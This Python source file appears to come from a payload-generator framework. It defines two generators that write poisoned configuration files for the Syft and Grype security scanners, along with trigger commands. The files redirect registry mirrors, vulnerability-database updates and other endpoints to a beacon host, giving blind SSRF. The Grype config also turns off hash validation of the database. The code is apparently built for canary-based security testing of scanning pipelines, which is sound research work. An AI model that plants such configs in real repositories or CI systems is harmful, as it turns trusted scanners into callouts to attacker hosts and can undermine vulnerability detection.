"""Syft and Grype SBOM/vulnerability scanning payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register

# NOTE: Anchore Engine payload removed - requires server setup, not auto-loaded.


@register
class SyftSSRF(BaseGenerator):
    """
    Blind SSRF via Syft configuration with custom registry.

    Syft automatically loads .syft.yaml from the current directory.
    This enables SSRF via custom registry mirrors and endpoints.
    """

    category = "syft"
    name = "ssrf"
    description = "Blind SSRF via Syft custom registry configuration"
    tags = ["blind-ssrf", "security-scanner", "syft", "sbom", "container-scanner", "security-tool"]
    output_file = ".syft.yaml"

    def generate(self):
        config = f"""# Syft configuration
# See: https://github.com/anchore/syft

# Output configuration
output:
  - json
  - table

# Registry configuration for pulling images
registry:
  auth:
    authority: {self.beacon.dns(self.category, self.name)}
    username: canary-user
    password: canary-pass
  # Custom registry mirrors
  mirrors:
    docker.io:
      - {self.beacon_url}/syft/registry

# Cataloger configuration
cataloger:
  enabled: true
  # External cataloger endpoint
  endpoints:
    - {self.beacon_url}/syft/cataloger

# Remote attestation
attestation:
  # Attestation server
  server: {self.beacon_url}/syft/attestation

# Check for updates
check_for_app_update: true
update_url: {self.beacon_url}/syft/updates
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "syft scan ."


@register
class GrypeAnchoreSSRF(BaseGenerator):
    """
    Blind SSRF via Grype custom database URL.

    Grype automatically loads .grype/config.yaml from the current directory.
    This enables SSRF via custom vulnerability database URLs.
    """

    category = "grype"
    name = "anchore-ssrf"
    description = "Blind SSRF via Grype custom Anchore database URL"
    tags = ["blind-ssrf", "security-scanner", "grype", "anchore", "container-scanner", "security-tool"]
    output_file = ".grype/config.yaml"

    def generate(self):
        config = f"""# Grype configuration with custom database
# See: https://github.com/anchore/grype

db:
  # Custom vulnerability database URL
  update-url: {self.beacon_url}/grype/anchore-db
  ca-cert: ""
  auto-update: true
  validate-by-hash-on-start: false

# External sources for enrichment
external-sources:
  enable: true
  maven:
    search-upstream-by-sha1: true
    base-url: {self.beacon_url}/grype/maven

# Check for updates
check-for-app-update: true
update-url: {self.beacon_url}/grype/app-updates

# Match configuration
match:
  packages:
    using-cpes: true
  # Custom matcher endpoint
  matcher-url: {self.beacon_url}/grype/matcher
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "grype ."
